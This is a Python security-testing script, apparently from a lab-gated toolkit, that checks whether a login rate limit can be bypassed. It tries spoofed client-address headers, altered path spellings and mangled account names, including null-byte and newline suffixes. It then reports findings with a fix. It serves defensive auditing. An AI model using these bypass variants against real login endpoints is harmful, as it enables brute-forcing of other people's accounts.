"""[EXPLOIT: lab-only] rate-limit-matrix — once ONE endpoint has started to
refuse, which small change of the request makes it answer again? (CWE-307)

Gate (core/lab_gate.py, before the first request): env LAB=1; a
non-loopback target also needs LAB_REMOTE_ACK=<written authorisation>.
Use a canary account that is yours, with a wrong password. The account may
get locked.

Niche vs existing code: rate_limit_validator asks whether a limit exists,
exploit_playbooks `lockout` proves a missing one. This skill tests whether an
existing limit can be avoided.

Method:
  1. Repeat the captured request until the answer changes, at most 15 times.
     No change -> a lead (no limit seen), and the skill stops.
  2. Send variants: client address headers, spellings of the path, spellings
     of the account name (--account-field).
  3. A variant counts only when it gets the ORIGINAL answer twice and the
     unchanged request is still refused right after. If the limit has ended
     by itself meanwhile, nothing is claimed.

Exit: 0 report written; 2 refused / input error.
"""
from __future__ import annotations

import argparse
import json
import secrets
import sys
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "core"))
from findings import make_finding, write_findings  # noqa: E402
from http_probe import BudgetExceeded, Probe, parse_raw_request, same_page  # noqa: E402
import lab_gate  # noqa: E402

TOOL = "rate-limit-matrix"
SCHEMA = "secai.rate-limit-matrix/1"
ATTEMPTS = 15
BUDGET = 90
ADDRESS_HEADERS = ("X-Forwarded-For", "X-Real-IP", "X-Client-IP", "X-Originating-IP", "X-Remote-IP", "X-Remote-Addr", "True-Client-IP",
                   "CF-Connecting-IP", "Fastly-Client-IP", "X-Cluster-Client-IP", "Client-IP", "Forwarded")


def _address() -> str:
    return f"198.51.100.{1 + secrets.randbelow(254)}"  # documentation range


def replace_field(body: bytes, field: str, change) -> "bytes | None":
    """Body with change(value) applied to one form or JSON field; None when it is not there."""
    text = body.decode("utf-8", "replace")
    try:
        doc = json.loads(text)
        if isinstance(doc, dict) and isinstance(doc.get(field), str):
            return json.dumps({**doc, field: change(doc[field])}).encode()
    except json.JSONDecodeError:
        pass
    pairs = urllib.parse.parse_qsl(text, keep_blank_values=True)
    if any(k == field for k, _ in pairs):
        return urllib.parse.urlencode([(k, change(v) if k == field else v) for k, v in pairs]).encode()
    return None


def variants(req: dict, field: "str | None") -> list[tuple[str, "object"]]:
    """(name, function returning (url, headers, body)); fresh values on every call."""
    url, headers, body = req["url"], req["headers"], req["body"]
    p = urllib.parse.urlsplit(url)
    out = []
    for h in ADDRESS_HEADERS:
        out.append((f"header:{h}", lambda h=h: (url, {**headers, h: f"for={_address()}" if h == "Forwarded" else _address()}, body)))
    path = p.path.rstrip("/") or "/"
    for name, new in (("trailing-slash", path + "/"), ("double-slash", "/" + path), ("case", path.upper() if path != path.upper() else path.lower()),
                      ("encoded-letter", path[:-1] + f"%{ord(path[-1]):02X}"), ("dot-segment", path.rpartition("/")[0] + "/./" + path.rpartition("/")[2]),
                      ("semicolon", path + ";x=1")):
        out.append((f"path:{name}", lambda new=new: (urllib.parse.urlunsplit(p._replace(path=new)), headers, body)))
    out.append(("path:query", lambda: (url + ("&" if p.query else "?") + "x=" + secrets.token_hex(3), headers, body)))
    if field:
        for name, change in (("case", lambda v: v.swapcase()), ("space", lambda v: v + " "), ("leading-space", lambda v: " " + v),
                             ("null", lambda v: v + "\0"), ("newline", lambda v: v + "\n")):
            out.append((f"account:{name}", lambda change=change: (url, headers, replace_field(body, field, change))))
    return out


def audit(url: str, obs: dict) -> tuple[list[dict], dict]:
    """Pure: {reached, limited_after, hits, ended} -> (rows, meta)."""
    meta = {"url": url, "schema": SCHEMA, "limited_after": obs["limited_after"], "bypasses": [h["name"] for h in obs["hits"]],
            "tried": obs["tried"]}
    common = {"tool": TOOL, "target_url": url, "lab_only": True, "status": "confirmed"}
    fix = ("Count attempts per account and per network after normalising both, take the client address only from your own proxy, and apply "
           "the limit in the application, not only on one path at the edge.")
    if obs["hits"]:
        h = obs["hits"][0]
        return [make_finding(
            **common, title=f"Rate limit can be avoided on {url}", severity="medium", cwe="CWE-307",
            description=f"After {obs['limited_after']} attempts the endpoint refused. These changes got the normal answer again, twice, while the "
                        f"unchanged request was still refused: {', '.join(meta['bypasses'])}.", recommendation=fix, request=h["request"],
            response=h["response"], poc="\n".join(f"{x['name']}: {x['request'].splitlines()[0]}" for x in obs["hits"]),
            evidence_kind="differential", verdict=3, confidence=1.0,
            extra={"category": "PROVEN", "safety_class": "active-probe", "bypasses": meta["bypasses"]})], meta
    if obs["reached"] and obs["limited_after"] is None:
        return [make_finding(
            **common, title=f"No limit seen after {ATTEMPTS} attempts on {url}", severity="low", cwe="CWE-307",
            description=f"{ATTEMPTS} identical attempts got the same answer. A limit may start later or act elsewhere.", recommendation=fix,
            evidence_kind="request-response", verdict=1, confidence=0.5,
            extra={"category": "LEAD", "safety_class": "active-probe"})], meta
    why = ("The host did not answer; this is unknown, not clean." if not obs["reached"] else
           "The limit ended by itself during the run, so nothing can be concluded. Repeat with a longer limit." if obs["ended"] else
           f"The limit held against {obs['tried']} variants.")
    unknown = not obs["reached"] or obs["ended"]
    common["status"] = "unconfirmed" if unknown else "confirmed"
    return [make_finding(**common, title=f"No way around the limit shown on {url}", severity="info", description=why,
                         evidence_kind="request-response", finding_class="posture", verdict=0, confidence=1.0,
                         extra={"category": "MISC" if unknown else "CLEAR"})], meta


def observe(req: dict, field: "str | None", probe: Probe) -> dict:
    obs = {"reached": False, "limited_after": None, "hits": [], "tried": 0, "ended": False}

    def plain() -> dict:
        return probe.send(req["url"], req["method"], req["headers"], req["body"] or None)
    first = plain()
    if first["status"] is None:
        return obs
    obs["reached"] = True
    for i in range(2, ATTEMPTS + 1):
        r = plain()
        if not same_page(first, r):
            obs["limited_after"] = i
            break
    if obs["limited_after"] is None:
        return obs
    try:
        for name, make in variants(req, field):
            obs["tried"] += 1
            url, headers, body = make()
            r = probe.send(url, req["method"], headers, body or None)
            if not same_page(first, r):
                continue
            url, headers, body = make()
            again = probe.send(url, req["method"], headers, body or None)
            if same_page(first, plain()):  # the unchanged request works again: the limit is simply over
                obs["ended"] = True
                obs["hits"] = []
                return obs
            if same_page(first, again):
                obs["hits"].append({"name": name, "request": r["request"], "response": f"HTTP {r['status']}\n{r['body'][:200]}"})
    except BudgetExceeded:
        pass
    return obs


def main(argv: "list[str] | None" = None) -> int:
    ap = argparse.ArgumentParser(description="[EXPLOIT: lab-only] rate-limit-matrix: can an existing attempt limit be avoided? "
                                             "Requires env LAB=1.")
    ap.add_argument("--request", required=True, help="raw request with your canary account and a wrong password")
    ap.add_argument("--scheme", choices=["https", "http"], default="https")
    ap.add_argument("--account-field", help="body field with the account name, for the account variants")
    ap.add_argument("--out", default="rate_limit_matrix.json")
    args = ap.parse_args(argv)
    try:
        req = parse_raw_request(Path(args.request).read_text(encoding="utf-8", errors="replace"), args.scheme)
    except (OSError, ValueError) as exc:
        print(f"[{TOOL}] input error: {exc}", file=sys.stderr)
        return 2
    refused, gate = lab_gate.check(req["url"], TOOL)
    if refused is not None:
        return refused
    if args.account_field and replace_field(req["body"], args.account_field, str) is None:
        print(f"[{TOOL}] input error: field {args.account_field!r} is not in the request body", file=sys.stderr)
        return 2
    probe = Probe(BUDGET, user_agent="secai-ratelimit-lab")
    rows, meta = audit(req["url"].partition("?")[0], observe(req, args.account_field, probe))
    meta.update(gate)
    meta.update({"requests": probe.sent, "safety_class": "active-probe", "tier": "exploit-lab", "lab_only": True})
    write_findings(args.out, rows, meta)
    print(f"{TOOL}: limited_after={meta['limited_after']} bypasses={meta['bypasses']} ({probe.sent} requests) -> {args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
